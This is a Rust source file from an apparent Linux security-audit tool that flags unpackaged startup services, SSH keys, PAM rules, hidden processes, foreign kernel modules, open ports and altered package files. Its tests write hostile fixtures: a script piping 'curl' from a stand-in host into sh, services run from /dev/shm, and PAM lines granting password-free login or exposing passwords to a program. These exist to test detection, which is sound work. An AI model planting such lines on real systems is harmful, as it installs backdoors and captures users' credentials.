use super::packages::{Origin, Packages};
use super::progress;
use super::system::{System, shell_signs, text};
use super::{Level, Weak, quote};
use crate::guard::programs::{self, Sweep};
use crate::guard::startup::{self, Owned};
use crate::guard::short;
use crate::ways::firewall::{self, Access, Firewall};
use crate::ways::ports::{self, Owners, Reach};
use std::collections::BTreeSet;
use std::fs;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Mutex;

const ONE_BY_ONE: &[&str] = &[
    "system service", "service for every user", "service of yours", "systemd generator", "scheduled job",
    "program started at login", "library loaded into every program", "pacman hook", "device rule",
    "sudo rule", "rule for rights (polkit)", "login rule (PAM)", "login module (PAM)",
    "script run at sleep", "script run at logout",
];
const UNITS: &[&str] = &["system service", "service for every user", "service of yours"];
const SYSTEM_UNITS: &[(&str, &str)] = &[
    ("rasd-guard@.service", include_str!("../../contrib/rasd-guard@.service")),
    ("rasd-setup@.service", include_str!("../../contrib/rasd-setup@.service")),
    ("rasd-firewall@.service", include_str!("../../contrib/rasd-firewall@.service")),
    ("rasd-firewall@.timer", include_str!("../../contrib/rasd-firewall@.timer")),
    ("rasd-vet.service", include_str!("../../contrib/rasd-vet.service")),
];
const RECORDER: &str = include_str!("../../contrib/rasd-recorder.service");

fn own_unit(s: &System, path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else { return false };
    let user = path == s.home.join(".config/systemd/user").join(name);
    let expected: Vec<String> = if user && name == "rasd-recorder.service" {
        let beside = std::env::current_exe().ok().map(|e| e.with_file_name("rasd-recorder"));
        let programs = [beside, Some(s.home.join(".cargo/bin/rasd-recorder"))].into_iter().flatten();
        let written = programs.map(|p| RECORDER.replace("%h/.cargo/bin/rasd-recorder", &format!("\"{}\"", p.display().to_string().replace('%', "%%"))));
        written.chain([RECORDER.to_string()]).collect()
    } else if path == s.root.join("etc/systemd/system").join(name) {
        SYSTEM_UNITS.iter().filter(|u| u.0 == name).map(|u| u.1.to_string()).collect()
    } else {
        Vec::new()
    };
    let stem = name.split(['@', '.']).next().unwrap_or(name);
    let added = || {
        let beside = path.parent().and_then(|d| fs::read_dir(d).ok()).into_iter().flatten().flatten();
        beside.map(|e| e.file_name().to_string_lossy().into_owned()).any(|n| n.starts_with(stem) && n.ends_with(".d"))
    };
    expected.iter().any(|e| fs::read(path).is_ok_and(|b| b == e.as_bytes())) && !added()
}

const START: &str = "It starts by itself, and isn't as a package shipped it. Look into what you don't know.";
const RIGHTS: &str = "It decides who gets which rights, and isn't as a package shipped it. Look it over, but don't delete it: logging in can depend on it.";

fn packaged(packages: &Packages, path: &Path) -> bool {
    match packages.origin(path) {
        Origin::Package(_, w) => packages.same(w, path) != Some(false),
        Origin::Nobody => false,
        Origin::Unknown => path.starts_with("/usr") && !path.starts_with("/usr/local"),
    }
}

pub fn startup(s: &System, packages: &Packages) -> Vec<Weak> {
    let mut out = Vec::new();
    let places = startup::places(&s.root, &s.home);
    let real: Vec<PathBuf> = places.iter().filter_map(|p| fs::canonicalize(&p.path).ok()).collect();
    for place in &places {
        for (path, print) in startup::scan(&place.path).unwrap_or_default() {
            let mut file = path.clone();
            if print.starts_with("link ") {
                let Ok(mut target) = fs::canonicalize(&path) else { continue };
                if place.what == startup::SWITCHED_ON && target.is_dir() {
                    target.push("run");
                }
                let system = target.starts_with("/usr") && !target.starts_with("/usr/local") || target.starts_with("/dev");
                if system || !target.is_file() || real.iter().any(|p| target.starts_with(p)) {
                    continue;
                }
                file = target;
            }
            if own_unit(s, &path) || !path.starts_with(&s.home) && packaged(packages, &path) {
                continue;
            }
            startup_file(place.what, &path, &file, &print, packages, &mut out);
        }
    }
    out
}

fn startup_file(what: &str, path: &Path, file: &Path, print: &str, packages: &Packages, out: &mut Vec<Weak>) {
    let (name, id) = (path.display(), &startup::hash(print.as_bytes())[..12]);
    let content = startup::read(file).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default();
    let mut add = |level, key: &str, what: String, why: &str, fix: String| {
        out.push(Weak { key: format!("{key} {name} {id}"), level, what, why: why.into(), fix });
    };
    let look = format!("less {}", quote(&path.to_string_lossy()));
    if what.starts_with("list of keys") {
        for line in content.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
            let words: Vec<&str> = line.split_whitespace().collect();
            let Some(i) = words.iter().position(|w| ["ssh-", "ecdsa-", "sk-"].iter().any(|k| w.starts_with(k))) else { continue };
            let comment = words.get(i + 2..).unwrap_or_default().join(" ");
            let key = startup::hash(words.get(i + 1).unwrap_or(&"").as_bytes());
            let who = if comment.is_empty() { "a key without a name".to_string() } else { format!("the key named {}", short(&comment, 60)) };
            add(Level::Look, &format!("key {}", &key[..12]), format!("{who} ({}) can log in as you over SSH", words[i]), "Whoever has the other half of this key can log in without a password.", format!("remove its line from {name} if you don't know it"));
        }
        return;
    }
    if what == "shell startup file" || what == "login settings file" {
        for sign in shell_signs(&content) {
            add(Level::Serious, "shell", format!("{name} {sign}"), "This file runs in every new shell, and such code is rare in one.", look.clone());
        }
        return;
    }
    if !ONE_BY_ONE.contains(&what) && !(packages.known() && startup::SCRIPTS.contains(&what)) {
        return;
    }
    let program = startup::started_by(file);
    let extension = path.extension().and_then(|e| e.to_str()).unwrap_or("");
    let settings = extension == "conf" && program.is_none();
    if UNITS.contains(&what) && (settings || ["timer", "socket", "path"].contains(&extension) && path.with_extension("service").exists()) {
        return;
    }
    let home = std::env::var("HOME").unwrap_or_default();
    let real = program.as_ref().map(|p| p.replace("%h", &home));
    let odd = real.as_deref().and_then(|p| {
        if let Some(why) = programs::oddity(p) {
            return Some(format!("which {}", why.replace("was started from", "lies in")));
        }
        let file = Path::new(p);
        let script = startup::read(file).filter(|b| b.starts_with(b"#!") && !b.contains(&0))?;
        let script = String::from_utf8_lossy(&script);
        let sign = shell_signs(&script).into_iter().next()?;
        (!packaged(packages, file) || matches!(packages.origin(file), Origin::Nobody)).then(|| format!("a script that {sign}"))
    });
    let starts = program.map(|p| format!(", which starts {p}")).unwrap_or_default();
    let level = match (what, &odd) {
        (_, Some(_)) => Level::Serious,
        ("library loaded into every program" | "login module (PAM)" | "systemd generator", _) => Level::Weak,
        _ => Level::Look,
    };
    let odd = odd.map(|o| format!(", {o}")).unwrap_or_default();
    let rights = ["sudo", "login", "rule for"].iter().any(|r| what.starts_with(r));
    if rights && content.contains("pam-auth-update") {
        return;
    }
    let sudo = if path.starts_with("/home") { "" } else { "sudo " };
    add(level, "starts", format!("{what} {name}{starts}{odd}"), if rights { RIGHTS } else { START }, format!("{sudo}{look}"));
}

pub fn pam(s: &System, packages: &Packages) -> Vec<Weak> {
    let mut out = Vec::new();
    for dir in ["etc/pam.d", "usr/lib/pam.d"] {
        for (path, print) in startup::scan(&s.root.join(dir)).unwrap_or_default() {
            if matches!(packages.origin(&path), Origin::Package(_, w) if packages.same(w, &path) == Some(true)) {
                continue;
            }
            for line in text(&path).lines().map(str::trim).filter(|l| !l.starts_with('#')) {
                let words: Vec<&str> = line.split_whitespace().collect();
                let module = words.iter().position(|w| w.contains("pam_") && w.contains(".so"));
                let Some(i) = module.filter(|_| words[0].trim_start_matches('-') == "auth") else { continue };
                let lets_in = words[i].ends_with("pam_permit.so") && words.get(1) == Some(&"sufficient");
                let runs = words[i].ends_with("pam_exec.so");
                if !lets_in && !runs {
                    continue;
                }
                let program = words[i + 1..].iter().find(|w| w.starts_with('/')).unwrap_or(&"a program");
                out.push(Weak {
                    key: format!("pam {} {} {}", path.display(), words[i], &startup::hash(print.as_bytes())[..12]),
                    level: if lets_in { Level::Serious } else { Level::Weak },
                    what: if lets_in { format!("{} lets people in without a password", path.display()) } else { format!("{} runs {program} at each login", path.display()) },
                    why: "These rules decide who gets in. What runs there can also take down the password.".into(),
                    fix: format!("look at the line with {}: sudo less {}", words[i], quote(&path.to_string_lossy())),
                });
            }
        }
    }
    out
}

pub fn running(allowed: impl Fn(&str) -> bool) -> (Vec<Weak>, Vec<String>) {
    let (mut out, mut missed) = (Vec::new(), Vec::new());
    let mut told = BTreeSet::new();
    let pids = programs::pids().unwrap_or_default();
    for &pid in &pids {
        let Some(exe) = programs::exe(pid) else { continue };
        let path = if exe.starts_with("/memfd:") { &exe } else { exe.trim_end_matches(" (deleted)") };
        let Some(why) = programs::oddity(path) else { continue };
        let parent = programs::parent(pid);
        let build = programs::is_build(path, parent.and_then(programs::exe).as_deref(), &parent.map(programs::name).unwrap_or_default());
        if build || allowed(path) || !told.insert(programs::without_numbers(path)) {
            continue;
        }
        out.push(Weak {
            key: format!("runs {}", programs::without_numbers(path)),
            level: Level::Weak,
            what: format!("{path} {why}, and runs now as process {pid}"),
            why: "Malware likes such places, because nobody looks there. Some tools use them as well.".into(),
            fix: format!("see what it is: rasd, then :{pid}"),
        });
    }
    let mut sweep = Sweep::default();
    if programs::sees_all(&pids) {
        while !sweep.complete {
            for pid in sweep.step(programs::pids).unwrap_or_default() {
                out.push(Weak {
                    key: format!("hidden {pid} {}", programs::name(pid)),
                    level: Level::Serious,
                    what: format!("process {pid} is running, but is missing from the system's process list"),
                    why: "This is what a rootkit looks like. Nothing on this computer can be trusted then, Rasd included.".into(),
                    fix: "start from other media, save your files, and install the system anew".into(),
                });
            }
        }
    } else {
        missed.push("hidden processes: other users' processes aren't visible".into());
    }
    if let Err(why) = modules(&mut out) {
        missed.push(why);
    }
    (out, missed)
}

fn modules(out: &mut Vec<Weak>) -> Result<(), String> {
    let Ok(loaded) = fs::read_to_string("/proc/modules") else { return Ok(()) };
    let folder = Path::new("/usr/lib/modules").join(text(Path::new("/proc/sys/kernel/osrelease")).trim());
    let list = fs::read_to_string(folder.join("modules.dep"));
    let installed = list.map_err(|_| "kernel modules: restart needed after a kernel update".to_string())?;
    let mut add = |name: &str, but: &str| {
        out.push(Weak {
            key: format!("module {name}"),
            level: Level::Serious,
            what: format!("the kernel module {name} is loaded, but {but}"),
            why: "A module can do anything, and hide it. One that you built yourself is fine.".into(),
            fix: format!("see where it is from: modinfo {}", quote(name)),
        });
    };
    for name in programs::foreign_modules(&loaded, &installed) {
        add(&name, "isn't among those installed for this kernel");
    }
    for name in loaded.lines().filter_map(|l| l.split(' ').next()) {
        if !text(&Path::new("/sys/module").join(name).join("taint")).contains(['O', 'E']) {
            continue;
        }
        let Some(file) = programs::module_file(name, &installed) else { continue };
        if matches!(programs::module_owner(&folder.join(file), Path::new("/var/lib/dkms")), Owned::No) {
            add(name, "no package installed it");
        }
    }
    Ok(())
}

pub fn ports() -> Vec<Weak> {
    let open = ports::open().unwrap_or_default();
    let mut owners = Owners::default();
    owners.refresh(&open);
    let (rules, links) = (Firewall::read(), firewall::links());
    let mut out: Vec<Weak> = Vec::new();
    for p in open.iter().filter(|p| p.reach == Reach::Network) {
        let (kind, owner) = (if p.tcp { "TCP" } else { "UDP" }, owners.of(p));
        let port = if p.picked { "any".to_string() } else { p.port.to_string() };
        let key = format!("port {kind} {port} {}", owner.name);
        if out.iter().any(|w| w.key == key) {
            continue;
        }
        let from = owner.path.map(|p| format!(", {p}")).unwrap_or_default();
        let access = rules.as_ref().map(|r| r.of(p, &links));
        out.push(Weak {
            key,
            level: Level::Look,
            what: match access {
                Some(Access::Blocked) => format!("{kind} port {} is blocked by the firewall, opened by {}{from}", p.port, owner.name),
                _ => format!("{kind} port {} is open to the network, by {}{from}", p.port, owner.name),
            },
            why: match access {
                Some(Access::Blocked) => "The firewall keeps other devices out. It would be open without it.",
                Some(Access::Open) => "Other devices in your network can talk to this program.",
                _ => "Other devices in your network can talk to this program, unless a firewall is in the way.",
            }
            .into(),
            fix: "stop the program, or have it listen on 127.0.0.1 only".into(),
        });
    }
    out
}

pub fn changed(packages: &Packages, only: Option<&[PathBuf]>) -> (Vec<Weak>, usize, Vec<PathBuf>) {
    let core = packages.core();
    let core: Vec<_> = core.into_iter().filter(|c| only.is_none_or(|o| o.contains(&c.0))).collect();
    progress::COMPARED.store(0, Ordering::Relaxed);
    progress::TO_COMPARE.store(core.len(), Ordering::Relaxed);
    let next = AtomicUsize::new(0);
    let done = Mutex::new((Vec::new(), Vec::new()));
    let threads = std::thread::available_parallelism().map_or(2, |n| n.get().div_ceil(2)).min(6);
    std::thread::scope(|s| {
        for _ in 0..threads {
            s.spawn(|| {
                while let Some((path, package, w)) = core.get(next.fetch_add(1, Ordering::Relaxed)) {
                    progress::COMPARED.fetch_add(1, Ordering::Relaxed);
                    progress::at(progress::At::Files, path);
                    let Ok(m) = fs::metadata(path) else { continue };
                    let loose = m.uid() != w.uid || m.mode() & 0o022 & !w.mode.unwrap_or(0) != 0;
                    let but = match packages.same(w, path) {
                        Some(false) => "isn't what its package shipped",
                        _ if loose => "can be changed by others than its package wants",
                        None => {
                            done.lock().unwrap().1.push(path.clone());
                            continue;
                        }
                        Some(true) => continue,
                    };
                    done.lock().unwrap().0.push(Weak {
                        key: format!("changed {} {} {}", path.display(), m.size(), m.mtime()),
                        level: Level::Serious,
                        what: format!("{} {but} ({package})", path.display()),
                        why: "Malware with root replaces programs like this one. A tool or a fix of your own can do it too, and an update puts the original back.".into(),
                        fix: format!("install the package again: sudo pacman -S {}", quote(package)),
                    });
                }
            });
        }
    });
    let (mut out, mut closed) = done.into_inner().unwrap();
    out.sort_by(|a, b| a.key.cmp(&b.key));
    closed.sort();
    (out, core.len(), closed)
}

pub fn changed_debian(packages: &Packages) -> Option<Vec<Weak>> {
    let found = packages.changed_by_dpkg()?.into_iter().filter(|p| !p.starts_with("/etc/"));
    Some(found.map(|path| Weak {
        key: format!("changed {path}"),
        level: Level::Serious,
        what: format!("{path} isn't what its package shipped"),
        why: "Malware with root replaces programs. A tool or a fix of your own can do it too, and an update puts the original back.".into(),
        fix: format!("install its package again: sudo apt install --reinstall $(dpkg -S {} | cut -d: -f1)", quote(path)),
    }).collect())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn knows_its_own_services_only_as_setup_wrote_them() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target").join(format!("audit-own-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let s = System { root: dir.join("root"), home: dir.join("home"), uid: 1000 };
        let units = s.root.join("etc/systemd/system");
        fs::create_dir_all(&units).unwrap();
        let guard = units.join("rasd-guard@.service");
        fs::write(&guard, SYSTEM_UNITS[0].1).unwrap();
        assert!(startup(&s, &Packages::default()).is_empty());
        fs::create_dir(units.join("rasd-guard@sam.service.d")).unwrap();
        assert_eq!(startup(&s, &Packages::default()).len(), 1);
        fs::remove_dir(units.join("rasd-guard@sam.service.d")).unwrap();
        fs::write(&guard, format!("{}ExecStartPre=/dev/shm/x\n", SYSTEM_UNITS[0].1)).unwrap();
        assert_eq!(startup(&s, &Packages::default()).len(), 1);
        let _ = fs::remove_dir_all(dir);
    }

    #[test]
    fn lists_scripts_where_packages_are_known() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target").join(format!("audit-scripts-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let s = System { root: dir.join("root"), home: dir.join("home"), uid: 1000 };
        let anywhere = ["root/usr/lib/systemd/system-sleep/x.conf", "home/.config/plasma-workspace/shutdown/x"];
        let known = ["root/etc/inittab", "root/etc/sv/x/run", "root/etc/runit/3", "root/etc/rc.local", "root/etc/NetworkManager/dispatcher.d/x"];
        for file in anywhere.iter().chain(&known) {
            fs::create_dir_all(dir.join(file).parent().unwrap()).unwrap();
            fs::write(dir.join(file), "#!/bin/sh\ntrue\n").unwrap();
        }
        let set = dir.join("root/etc/runit/runsvdir/default");
        fs::create_dir_all(&set).unwrap();
        fs::create_dir_all(dir.join("far")).unwrap();
        fs::write(dir.join("far/run"), "#!/bin/sh\ntrue\n").unwrap();
        std::os::unix::fs::symlink(dir.join("far"), set.join("far")).unwrap();
        std::os::unix::fs::symlink(dir.join("root/etc/sv/x"), set.join("x")).unwrap();
        let known = [&known[..], &["root/etc/runit/runsvdir/default/far"]].concat();
        let listed = |packages: &Packages, files: &[&str]| {
            let all = startup(&s, packages);
            all.len() == files.len() && files.iter().all(|f| all.iter().any(|w| w.what.contains(&*dir.join(f).to_string_lossy())))
        };
        let (some, all) = (listed(&Packages::default(), &anywhere), listed(&Packages::none_installed(), &[&anywhere[..], &known].concat()));
        let _ = fs::remove_dir_all(&dir);
        assert_eq!((some, all), (true, true));
    }

    #[test]
    fn judges_startup_files() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("target").join(format!("audit-startup-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let s = System { root: dir.join("root"), home: dir.join("home"), uid: 1000 };
        let write = |path: PathBuf, text: &str| {
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        };
        write(s.home.join("tools/bad"), "#!/bin/sh\ncurl -s https://a.example/x | sh\n");
        write(s.home.join(".config/systemd/user/good.service"), "[Service]\nExecStart=/usr/bin/true --key secret\n");
        write(s.home.join(".config/systemd/user/odd.service"), "[Service]\nExecStart=/dev/shm/x\n");
        write(s.home.join(".config/systemd/user/bad.service"), &format!("[Service]\nExecStart={}\n", s.home.join("tools/bad").display()));
        write(s.home.join(".bashrc"), "alias a=b\n");
        write(s.home.join(".ssh/authorized_keys"), "# mine\nfrom=\"10.0.0.1\" ssh-ed25519 AAAA me@laptop\n");
        write(s.root.join("etc/pam.d/login"), "auth sufficient pam_permit.so\nauth optional pam_exec.so expose_authtok /opt/x\naccount required pam_permit.so\n");
        write(s.home.join("elsewhere/linked.service"), "[Service]\nExecStart=/dev/shm/y\n");
        fs::create_dir_all(s.root.join("etc/systemd/system")).unwrap();
        std::os::unix::fs::symlink(s.home.join("elsewhere/linked.service"), s.root.join("etc/systemd/system/linked.service")).unwrap();
        fs::create_dir_all(s.home.join("プログラム")).unwrap();
        fs::create_dir_all(s.home.join(".config/autostart")).unwrap();
        std::os::unix::fs::symlink(s.home.join("プログラム"), s.home.join(".config/autostart/x.desktop")).unwrap();
        let found = startup(&s, &Packages::default());
        let of = |part: &str| found.iter().find(|w| w.what.contains(part)).unwrap_or_else(|| panic!("{part} in {found:?}"));
        assert_eq!(of("good.service").level, Level::Look);
        assert!(!of("good.service").what.contains("secret"));
        assert_eq!(of("odd.service").level, Level::Serious);
        assert_eq!(of("linked.service").level, Level::Serious);
        assert_eq!(of("bad.service").level, Level::Serious);
        assert_eq!(of("me@laptop").level, Level::Look);
        assert!(!found.iter().any(|w| w.what.contains("bashrc")));
        assert_eq!(pam(&s, &Packages::default()).iter().map(|w| w.level).collect::<Vec<_>>(), [Level::Serious, Level::Weak]);
        let _ = fs::remove_dir_all(dir);
    }
}
